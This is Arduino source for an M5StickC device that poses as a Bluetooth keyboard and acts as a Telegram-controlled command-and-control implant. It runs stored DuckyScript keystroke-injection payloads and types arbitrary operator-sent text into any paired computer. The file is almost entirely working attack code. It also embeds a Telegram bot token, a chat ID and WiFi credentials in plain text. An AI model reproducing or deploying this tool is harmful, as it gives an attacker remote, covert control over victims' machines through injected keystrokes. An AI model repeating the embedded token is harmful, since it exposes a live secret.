#include <M5StickC.h>
#include <BleKeyboard.h>
#include <WiFi.h>
#include <WiFiClientSecure.h>
#include <UniversalTelegramBot.h>
#include <SPIFFS.h>

const char* ssid = "M5stick";
const char* password = "12345678";
const char* botToken = "9183232829:AAEHKSbykIE0YODvKVMZEJIz1aS7fIGAq1I";
const String chatId = "6372925425";

WiFiClientSecure secured_client;
UniversalTelegramBot bot(botToken, secured_client);
BleKeyboard bleKeyboard("M5 Keyboard", "Sam", 100);
int botRequestDelay = 1000;
unsigned long lastTimeBotRan;

void setup() {
    M5.begin();
    M5.Lcd.setRotation(3);
    M5.Lcd.fillScreen(BLACK);
    M5.Lcd.setTextSize(1);
    M5.Lcd.setCursor(0, 10);
    M5.Lcd.println("C2 INIT...");
    
    if (!SPIFFS.begin(true)) {
        M5.Lcd.println("SPIFFS Mount Failed");
    }
    
    WiFi.mode(WIFI_STA);
    WiFi.begin(ssid, password);
    M5.Lcd.print("WiFi...");
    while (WiFi.status() != WL_CONNECTED) { delay(500); M5.Lcd.print("."); }
    M5.Lcd.println("\nWiFi OK");
    
    bleKeyboard.begin();
    secured_client.setCACert(TELEGRAM_CERTIFICATE_ROOT);
    bot.sendMessage(chatId, "C2 ONLINE. Use /scripts to run.", "");
}

void loop() {
    M5.update();
    if (millis() - lastTimeBotRan > botRequestDelay) {
        int numNewMessages = bot.getUpdates(bot.last_message_received + 1);
        while (numNewMessages) {
            handleNewMessages(numNewMessages);
            numNewMessages = bot.getUpdates(bot.last_message_received + 1);
        }
        lastTimeBotRan = millis();
    }
}

void handleNewMessages(int numNewMessages) {
    for (int i = 0; i < numNewMessages; i++) {
        String chat_id = String(bot.messages[i].chat_id);
        if (chat_id != chatId) continue;

        String text = bot.messages[i].text;
        
        if (text == "/scripts") {
            File root = SPIFFS.open("/");
            File file = root.openNextFile();
            String list = "Available scripts:\n";
            while (file) {
                list += "/run_" + String(file.name()) + "\n";
                file = root.openNextFile();
            }
            bot.sendMessage(chatId, list, "");
        }
        else if (text.startsWith("/run_")) {
            String filename = text.substring(5);
            if (!filename.startsWith("/")) filename = "/" + filename;
            File script = SPIFFS.open(filename, "r");
            if (script) {
                bot.sendMessage(chatId, "Executing...", "");
                executeDuckyScript(script);
                script.close();
                bot.sendMessage(chatId, "Finished.", "");
            } else {
                bot.sendMessage(chatId, "File not found.", "");
            }
        }
        else if (text.startsWith("/type ")) {
            bleKeyboard.print(text.substring(6));
            bot.sendMessage(chatId, "Typed.", "");
        }
    }
}

void executeDuckyScript(File script) {
    while (script.available()) {
        String line = script.readStringUntil('\n');
        line.trim();
        if (line.length() == 0 || line.startsWith("REM")) continue;
        
        if (line.startsWith("STRING ")) bleKeyboard.print(line.substring(7));
        else if (line.startsWith("DELAY ")) delay(line.substring(6).toInt());
        else if (line == "ENTER") bleKeyboard.write(KEY_RETURN);
        else if (line.startsWith("GUI ")) {
            bleKeyboard.press(KEY_LEFT_GUI);
            bleKeyboard.press(line.charAt(4));
            bleKeyboard.releaseAll();
        }
        delay(100);
    }
}